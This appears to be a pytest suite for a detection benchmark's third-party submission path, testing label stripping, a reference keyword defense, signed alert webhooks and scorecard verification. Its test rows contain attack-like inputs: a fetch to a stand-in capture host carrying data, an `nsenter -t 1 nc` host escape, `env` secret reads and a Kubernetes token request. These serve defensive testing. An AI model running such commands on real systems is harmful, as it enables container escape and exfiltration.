"""Third-party submission path: label-free wire stream -> BYO defense ->
signed webhook -> score -> verify.

`examples/keyword_defense.py` is the worked example for docs/SUBMIT.md.
These tests pin what a submission must not be able to get wrong: the wire
stream carries no ground truth, the defense refuses a labelled stream,
rules read the body shapes the pack emits, the benign floor's look-alikes
never page, and the one-command intake (examples/submit_reference.sh)
ends in a verified chain whose published card is the output of the
shipped defense file.
"""

import json
import socket
import subprocess
import threading
from http.server import ThreadingHTTPServer
from pathlib import Path

import pytest
import yaml

from adapters import wire
from adapters.webhook import AlertReceiver
from engine.emitter import emit, emit_rows
from examples import keyword_defense as kd
from scorer import verify as verify_mod
from scorer.score import score

ROOT = Path(__file__).resolve().parents[1]
PACK2 = ROOT / "packs" / "openai-2026-07"            # 4,560 rows: the e2e stays fast
PACK1 = ROOT / "packs" / "hf-2026-07"
FLOOR = ROOT / "packs" / "hf-2026-07-benign-floor"
RUBRIC = (ROOT / "scorer" / "rubric_v2.md").read_text(encoding="utf-8")
SECRET = "s3cr3t"
LABEL = "reference-keyword (pack-informed)"
PAGES = {"HIGH", "CRITICAL"}

STREAM = [
    {"seq": 0, "ts": "2026-07-09T02:28:00Z", "t": 0, "kind": "attack",
     "site": "worker", "logsource": "exec",
     "body": {"cmd": "env", "user": "runner"}},
    {"seq": 1, "ts": "2026-07-09T02:29:00Z", "t": 60, "kind": "benign",
     "site": "external", "logsource": "zeek_dns",
     "body": {"event": "dns-query", "qdn": "huggingface.co"}},
]


def wire_row(seq, logsource, body, site="sandbox", ts="2026-07-11T00:00:00Z"):
    return {"ts": ts, "seq": seq, "site": site, "logsource": logsource, "body": body}


def ids(alerts):
    return [a["rule_id"] for a in alerts]


def jsonl(path: Path) -> list[dict]:
    return [json.loads(ln) for ln in
            path.read_text(encoding="utf-8").splitlines() if ln.strip()]


def unstamp(row: dict) -> dict:
    """The alert as the defense sent it (the receiver adds `received`)."""
    return {k: v for k, v in row.items() if k != "received"}


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


# ----------------------------------------------------------------- the wire
def test_wire_jsonl_strips_labels(tmp_path: Path):
    events = wire.jsonl_events(STREAM)
    assert [tuple(e) for e in events] == [wire.OBSERVABLE, wire.OBSERVABLE]
    assert events[0]["seq"] == 0 and events[0]["body"] == {"cmd": "env", "user": "runner"}
    assert "t" not in events[0] and "kind" not in events[0]   # offset is ground truth too

    stream = tmp_path / "stream.jsonl"
    stream.write_text("".join(json.dumps(r) + "\n" for r in STREAM), encoding="utf-8")
    out = tmp_path / "wire.jsonl"
    assert wire.main(["--stream", str(stream), "--format", "jsonl", "--out", str(out)]) == 0
    lines = out.read_text(encoding="utf-8").splitlines()
    assert len(lines) == 2
    for ln, want in zip(lines, events):
        e = json.loads(ln)
        assert tuple(e) == wire.OBSERVABLE          # key order too: a connector's shape
        assert e == want
        for label in ("kind", "phase", "behavior", "prov", "anchor", "rung"):
            assert f'"{label}"' not in ln


# ------------------------------------------------------- the defense itself
def test_defense_refuses_a_labelled_stream(tmp_path: Path):
    """A stream that still carries ground truth is refused on the first row."""
    labelled = tmp_path / "stream.jsonl"
    labelled.write_text(emit(PACK2, seed=11, speed=1.0), encoding="utf-8")
    out = tmp_path / "alerts.jsonl"
    with pytest.raises(SystemExit, match="not a label-free"):
        kd.main(["--stream", str(labelled), "--out", str(out)])
    # and per row, whatever else is right about it
    with pytest.raises(SystemExit):
        next(kd.alerts_for(STREAM[0]))
    # alerts_for is a generator: the row is checked when it is first advanced
    with pytest.raises(SystemExit, match="missing"):
        next(kd.alerts_for({"logsource": "exec", "body": {}}))      # no seq


def test_rule_matching_shapes():
    # a dotted path into a nested body
    row = wire_row(1, "k8s", {
        "verb": "create",
        "objectRef": {"resource": "serviceaccounts", "subresource": "token"},
        "user": {"username": "arn:aws:sts::111122223333:assumed-role/platform-node-role/i-0abc"}})
    assert ids(kd.alerts_for(row)) == ["k8s-tokenrequest-outside-kubelet"]
    # a list matches if any element does
    row = wire_row(2, "hfapi", {"event": "repo.commit", "files": ["README.md", "drop.txt.gz"]})
    assert ids(kd.alerts_for(row)) == ["hub-dead-drop-blob"]
    # booleans are the text 'true' / 'false'; the benign CI bot does not page
    bot = {"actor": "internal-ci-app[bot]", "actor_is_bot": True}
    assert ids(kd.alerts_for(wire_row(3, "gh", {**bot, "user_agent": "git/2.43.0"}))) == \
        ["github-bot-outside-actions"]
    assert list(kd.alerts_for(wire_row(4, "gh", {**bot, "user_agent": "GitHub Actions"}))) == []
    # a site constraint narrows a rule to one telemetry site
    body = {"CommandLine": "ip addr"}
    assert "network-config-read" not in ids(kd.alerts_for(wire_row(5, "exec", body, site="worker")))
    assert "network-config-read" in ids(kd.alerts_for(wire_row(6, "exec", body, site="sandbox")))
    # the mongo allow-list rule has its own test below (an open question)
    # private addresses do not page; a public one does
    audit = {"verb": "list", "objectRef": {"resource": "secrets"}}
    assert "k8s-api-from-public-address" not in ids(
        kd.alerts_for(wire_row(9, "k8s", {**audit, "sourceIPs": ["10.12.3.4"]})))
    assert "k8s-api-from-public-address" in ids(
        kd.alerts_for(wire_row(10, "k8s", {**audit, "sourceIPs": ["203.0.113.9"]})))
    # `*` rules read the whole body from any logsource
    row = wire_row(11, "app", {"code": "fetch('https://capture.example.invalid/d?x=1')"})
    assert "staging-infrastructure" in ids(kd.alerts_for(row))
    # a flat key wins over the dotted path of the same name
    assert kd.Rule("t", "t", "HIGH", "x", ("a.b", r"^flat$")).hits({"a.b": "flat", "a": {"b": "nested"}})


@pytest.mark.xfail(strict=True, reason=(
    "The reference defense reads the path `users.0.user` and does not page on "
    "this shape - a `users` list - although the rule does fire on pack 1's own "
    "mongo rows (it is in all five published reference-defense alert logs of "
    "hf-2026-07). Pack 1 emits no `users` list on seed 11 (1,642 mongo rows), "
    "so this is the test's shape, not the stream's. Which side is wrong was not "
    "determined; the defense is frozen (its hash is published), so changing the "
    "rule means re-scoring the reference cards."))
def test_mongo_allow_list_read_through_a_list():
    login = {"msg": "Authentication succeeded", "users": [{"user": "api-reader", "db": "app"}]}
    assert list(kd.alerts_for(wire_row(7, "mongo", login))) == []
    login["users"][0]["user"] = "svc-backup"
    assert ids(kd.alerts_for(wire_row(8, "mongo", login))) == ["mongo-unknown-user"]


def test_alert_shape_order_and_purity():
    rows = [wire_row(i, "exec", {"CommandLine": "nsenter -t 1 nc"}, site="worker")
            for i in (3, 1, 2)]
    first, second = kd.evaluate(rows), kd.evaluate(rows)
    assert first == second                                  # pure: same stream, same alerts
    assert [a["seq"] for a in first] == [3, 1, 2]           # stream order, not time order
    for a in first:
        assert set(a) == {"seq", "severity", "rule_id", "rule_title", "site", "logsource", "ts"}
        assert a["rule_id"] == "host-namespace-enter" and a["severity"] == "HIGH"
        assert a["site"] == "worker" and a["logsource"] == "exec"


def test_suppression_window_is_opt_in():
    rows = [wire_row(i, "exec", {"CommandLine": "env"},
                     ts=f"2026-07-11T00:{i * 10:02d}:00Z") for i in range(3)]
    assert len(kd.evaluate(rows)) == 3                      # default: every match pages
    assert len(kd.evaluate(rows, suppress=3600)) == 1       # once per rule and site per window
    # two sites are two neighbors: each pages once
    rows[2]["site"] = "worker"
    assert len(kd.evaluate(rows, suppress=3600)) == 2


def test_reference_defense_never_pages_on_the_floor():
    """The floor's look-alikes (same tailscale curl, same token file, same
    `cat /proc/self/cgroup` ...) stay below HIGH - the Sigma core rule that
    pages 60 times a day on it is fed by the same `base64 -d` behavior."""
    rows = wire.jsonl_events(emit_rows(FLOOR, seed=11))
    alerts = kd.evaluate(rows)
    assert alerts                                           # not vacuous: LOW / MEDIUM do fire
    pages = [a for a in alerts if a["severity"] in PAGES]
    assert pages == []


# ------------------------------------------------------ the intake, end to end
class Receiver:
    """A signed receiver on an ephemeral port, writing into tmp_path."""

    def __init__(self, tmp_path: Path):
        self.out = tmp_path / "alerts.jsonl"
        self.journal = tmp_path / "alerts.jsonl.receipts.jsonl"
        AlertReceiver.out_path = self.out
        AlertReceiver.secret = SECRET
        self.srv = ThreadingHTTPServer(("127.0.0.1", 0), AlertReceiver)
        self.port = self.srv.server_address[1]
        self.thread = threading.Thread(target=self.srv.serve_forever, daemon=True)
        self.thread.start()

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()


def test_pager_signs_every_batch(tmp_path: Path):
    rx = Receiver(tmp_path)
    wire_path = tmp_path / "wire.jsonl"
    wire_path.write_text("".join(json.dumps(e) + "\n" for e in
                                 wire.jsonl_events(emit_rows(PACK2, seed=11))), encoding="utf-8")
    sent_path = tmp_path / "alerts-sent.jsonl"
    try:
        assert kd.main(["--stream", str(wire_path), "--out", str(sent_path),
                        "--webhook", f"http://127.0.0.1:{rx.port}/alerts",
                        "--secret", SECRET, "--batch", "7"]) == 0
    finally:
        rx.close()
    sent, received = jsonl(sent_path), jsonl(rx.out)
    assert sent and [unstamp(r) for r in received] == sent    # what was sent is what landed
    journal = jsonl(rx.journal)
    assert all(r["sig_ok"] for r in journal)
    assert sum(r["n_alerts"] for r in journal) == len(sent)
    assert max(r["n_alerts"] for r in journal) <= 7          # batched, never exceeded


def test_submit_reference_script_end_to_end(tmp_path: Path):
    """`sh examples/submit_reference.sh` on the small pack: one command from
    emit to a verified chain. Score and volume are the published card's."""
    port = free_port()
    out = tmp_path / "out"
    proc = subprocess.run(["sh", "examples/submit_reference.sh", "11", "packs/openai-2026-07",
                           str(out), str(port)], cwd=ROOT, capture_output=True, text=True,
                          timeout=300)
    assert proc.returncode == 0, proc.stdout[-2000:] + proc.stderr[-2000:]
    assert "verify: PASS" in proc.stdout
    assert "DWB_WEBHOOK_SECRET" not in proc.stdout + proc.stderr

    sent, received = jsonl(out / "alerts-sent.jsonl"), jsonl(out / "alerts.jsonl")
    assert sent and [unstamp(r) for r in received] == sent   # sent == received
    journal = jsonl(out / "alerts.jsonl.receipts.jsonl")
    assert all(r["sig_ok"] for r in journal)
    assert sum(r["n_alerts"] for r in journal) == len(received)
    # the defense only ever saw the stripped stream
    for ln in (out / "stream.wire.jsonl").read_text(encoding="utf-8").splitlines()[:50]:
        assert tuple(json.loads(ln)) == wire.OBSERVABLE

    card = json.loads((out / "scorecard.json").read_text(encoding="utf-8"))
    assert card["label"] == LABEL and card["seed"] == 11 and card["pack"] == "openai-2026-07"
    assert card["verdict"] == "caught fast, deployable"
    assert card["score"] == 76                 # docs/SUBMIT.md: the held-out pack-2 row
    assert card["escalated"] and card["escalation_precedes_first_rce"]
    assert card["late_by_visible_s"] == 0 and card["fp_high"] == 0
    # verified a second time, independently of the script, with the stream re-derived
    ok, msgs = verify_mod.verify(PACK2, out / "stream.jsonl", out / "alerts.jsonl",
                                 out / "scorecard.json", ROOT / "scorer" / "rubric_v2.md",
                                 receipts=out / "alerts.jsonl.receipts.jsonl", reemit=True)
    assert ok, msgs
    assert any("re-emitted" in m for m in msgs)


# ------------------------------------------------- the published row is the code
def test_published_reference_card_rederives_from_the_shipped_defense():
    """The pack-1 reference cards in docs/ are what this defense file
    produces, seed by seed - editing a rule means re-scoring, not editing."""
    scenario = yaml.safe_load((PACK1 / "scenario.yaml").read_text(encoding="utf-8"))
    cards = sorted((ROOT / "docs" / "scorecards" / "hf-2026-07").glob(
        "scorecard-hf-2026-07-reference-keyword-s*.json"))
    assert len(cards) == 5                                   # the leaderboard seeds
    for path in cards:
        card = json.loads(path.read_text(encoding="utf-8"))
        rows = emit_rows(PACK1, seed=card["seed"])
        fresh = score(rows, kd.evaluate(wire.jsonl_events(rows)), scenario, PACK1, RUBRIC)
        assert card["label"] == LABEL
        for field in verify_mod.SCORED_FIELDS:
            assert card[field] == fresh[field], (path.name, field)
